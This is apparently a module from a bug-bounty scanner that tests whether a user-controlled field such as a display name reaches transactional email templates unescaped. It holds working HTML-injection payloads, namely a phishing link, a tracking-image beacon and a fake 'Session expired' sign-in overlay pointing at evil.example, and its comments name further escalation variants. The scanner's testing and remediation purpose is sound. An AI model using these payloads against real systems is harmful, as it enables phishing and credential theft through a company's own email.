'use strict';

const util = require('../util');

/**
 * NEXUS-BOUNTY :: HTML injection in email (mail-triggered stored sink)
 * ---------------------------------------------------------------------------
 * The class that pays only when it lands in an *inbox*, not in a web page.
 * A display name, an org name, a support-ticket subject or a file name that
 * the product echoes into a transactional email is stored HTML — and the
 * email client (Outlook, Gmail web, Apple Mail) renders a different subset of
 * HTML than the app's own CSP-protected page does.
 *
 * Two things make this probe honest:
 *
 *   1. **It requires a mail sink.** It will not call a display name XSS when
 *      the value only renders in the app's DOM (that is `xss-stored`).
 *   2. **It needs the mail body, not the write response.** The probe accepts
 *      either a mail-sink endpoint (a preview/log route the operator names) or
 *      a response body that *is* the rendered mail (a template preview), and
 *      reports nothing when neither is available — because "I set my name to
 *      <b>x</b> and the API returned 200" is the report that gets closed.
 *
 * The payload is deliberately non-executing first: an inert marker proves the
 * value reaches the mail template unescaped. Escalation to `<img onerror>`,
 * `<a href="javascript:">` and a CSS/`<style>` overlay is the named next rung,
 * because which one works depends on the client the victim uses.
 */

const PAYLOADS = [
  {
    label: 'inert marker (reaches the template?)',
    value: 'nx-html-probe',
    re: /nx-html-probe/,
    severity: null,
    note: 'Reflection only. This is the control: it proves the field is rendered into the mail at all.',
  },
  {
    label: 'escaped-tag probe',
    value: '<b>nx-html</b>',
    re: /<b>nx-html<\/b>/,
    severity: 'Med',
    note: 'A raw tag surviving into the mail body means no HTML encoding on the sink.',
  },
  {
    label: 'link injection',
    value: '<a href="https://evil.example/nx">Reset your password</a>',
    re: /href="https:\/\/evil\.example\/nx"/,
    severity: 'High',
    note: 'A real anchor in a transactional mail is phishing inside the brand\'s own email.',
  },
  {
    label: 'image beacon',
    value: '<img src="https://evil.example/px.png" width="1" height="1">',
    re: /<img[^>]+evil\.example\/px\.png/i,
    severity: 'High',
    note: 'A remote image in a mail body is open-tracking, IP disclosure and a phishing surface.',
  },
  {
    label: 'style/overlay',
    value: '<div style="position:fixed;inset:0;background:#fff;z-index:9">Session expired. <a href="https://evil.example/login">Sign in</a></div>',
    re: /position:fixed[^>]*inset:0/i,
    severity: 'High',
    note: 'An overlay in an email client that honours style is a full-viewport credential phish inside the mail pane.',
  },
];

module.exports = {
  id: 'email-html-injection',
  name: 'HTML injection in email template',
  category: 'Injection',
  severity: 'High',
  description:
    'Writes an inert marker and three escalating HTML payloads into a user-controlled field, then reads the rendered mail from a preview/log endpoint. Only a payload that appears unescaped in the mail body is reported; a reflection in the web app is left to xss-stored.',
  tags: ['email', 'html-injection', 'phishing', 'stored'],
  intrusive: true,
  params: [
    { name: 'writePath', label: 'Field write endpoint', default: '/api/email/name', placeholder: '/api/profile' },
    { name: 'writeMethod', label: 'Write method', default: 'PATCH' },
    { name: 'field', label: 'Field name', default: 'displayName' },
    { name: 'renderPath', label: 'Mail preview endpoint', default: '/api/email/preview', help: 'A route that returns the rendered template. Blank = the write response is the mail body' },
    { name: 'renderField', label: 'Body field in the render response', default: 'html', help: 'Where the mail body lives in the JSON (html, body, preview)' },
    { name: 'auth', label: 'Authorization header', default: 'Bearer alice-lab' },
  ],

  async run(ctx) {
    const writePath = String(ctx.params.writePath || '/api/email/name');
    const writeMethod = String(ctx.params.writeMethod || 'PATCH').toUpperCase();
    const field = String(ctx.params.field || 'displayName');
    const renderPath = String(ctx.params.renderPath || '').trim();
    const renderField = String(ctx.params.renderField || 'html');
    const auth = String(ctx.params.auth || '');
    const headers = auth ? { Authorization: auth } : {};

    const original = await ctx.http(writePath, { headers });
    if (!original.ok) { ctx.log(`baseline read failed: ${original.error}`); return; }
    let originalValue = null;
    try {
      const parsed = JSON.parse(original.body);
      const bag = parsed && typeof parsed === 'object' ? (parsed.profile || parsed.data || parsed) : null;
      if (bag && field in bag) originalValue = bag[field];
    } catch (_) { /* leave null; restore will be skipped */ }

    const readMail = async () => {
      if (renderPath) {
        const res = await ctx.http(renderPath, { headers });
        if (!res.ok) return { ok: false, reason: res.error };
        let body = String(res.body || '');
        try {
          const parsed = JSON.parse(body);
          const picked = parsed && (parsed[renderField] || parsed.html || parsed.body || parsed.preview);
          if (typeof picked === 'string') body = picked;
        } catch (_) { /* the response itself is the mail */ }
        return { ok: true, status: res.status, body, url: res.url };
      }
      /* No preview route: the write response must carry the mail body. */
      return null;
    };

    /* The sink must be readable. Without it, a write alone proves nothing and
       this probe refuses to invent a finding. */
    if (renderPath) {
      const mail = await readMail();
      if (!mail || !mail.ok) {
        ctx.log(`the mail preview endpoint is not readable (${mail ? mail.reason : 'no body'}); without the rendered mail there is no mail sink to prove`);
        return;
      }
      if (!/<(?:html|body|table|p|div)\b/i.test(mail.body)) {
        ctx.log(`preview at ${renderPath} (${mail.status}) does not look like an email body; point renderPath at the template preview`);
        return;
      }
      ctx.log(`mail sink confirmed: ${renderPath} → ${mail.status}, ${mail.body.length} bytes of mail HTML`);
    } else {
      ctx.log('no renderPath: the write response will be treated as the mail body');
    }

    let markerSeen = false;
    for (const payload of PAYLOADS) {
      const write = await ctx.http(writePath, {
        method: writeMethod,
        headers,
        body: { [field]: payload.value },
      });
      if (!write.ok) { ctx.log(`${payload.label}: write failed (${write.error})`); continue; }
      if (write.status >= 400) { ctx.log(`${payload.label}: the write was refused (${write.status}); nothing stored`); continue; }

      let body = String(write.body || '');
      let sourceUrl = write.url;
      if (renderPath) {
        const mail = await readMail();
        if (mail && mail.ok) { body = mail.body; sourceUrl = mail.url; }
      }

      const hit = payload.re.test(body);
      ctx.log(`${payload.label} → write ${write.status}, rendered in mail=${hit}`);

      if (!payload.severity) {
        if (!hit) {
          ctx.log('the inert marker never reached the mail body; this field is not rendered into email and the class does not apply');
          break;
        }
        markerSeen = true;
        continue;
      }
      if (!markerSeen) {
        ctx.log('skipping the escalation rungs: the marker did not prove the field reaches the mail template');
        break;
      }
      if (!hit) {
        /* Check whether the tag was encoded instead of dropped - the clean
           negative the operator needs to see. */
        const encoded = payload.value.replace(/</g, '&lt;').replace(/>/g, '&gt;');
        if (body.includes(encoded)) ctx.log(`${payload.label}: the payload was HTML-encoded on the sink — correct behaviour`);
        continue;
      }

      ctx.finding({
        severity: payload.severity,
        title: `HTML injection in transactional email via "${field}" (${payload.label})`,
        endpoint: sourceUrl,
        param: field,
        payload: payload.value.slice(0, 200),
        confidence: 'confirmed',
        evidence: {
          writeStatus: write.status,
          renderedInMail: true,
          sink: renderPath || 'write response',
          sample: util.snippet(body, payload.value, 120),
          rung: payload.label,
          note: payload.note,
        },
        note:
          'Proof for the report is a screenshot of the received email plus the requested request that set the field. '
          + 'Escalate with the client-specific variant: Outlook classic honours most inline CSS; Gmail strips style but '
          + 'renders anchors and images; Apple Mail renders the most.',
        remediation:
          'HTML-encode every user-controlled value interpolated into an email template, and build mail from a template '
          + 'engine that escapes by default (not string concatenation). URLs in mail should be allowlisted to the product domain.',
      });
      /* One confirmed rung is enough; do not spray the mailbox. */
      await restore(ctx, writePath, writeMethod, headers, field, originalValue);
      return;
    }

    await restore(ctx, writePath, writeMethod, headers, field, originalValue);
    ctx.log('no unescaped HTML survived to the mail body: clean negative');
  },
};

async function restore(ctx, path, method, headers, field, value) {
  if (value === null || value === undefined) return;
  const res = await ctx.http(path, { method, headers, body: { [field]: value } });
  ctx.log(`restore ${field} → ${res.status || res.error}`);
}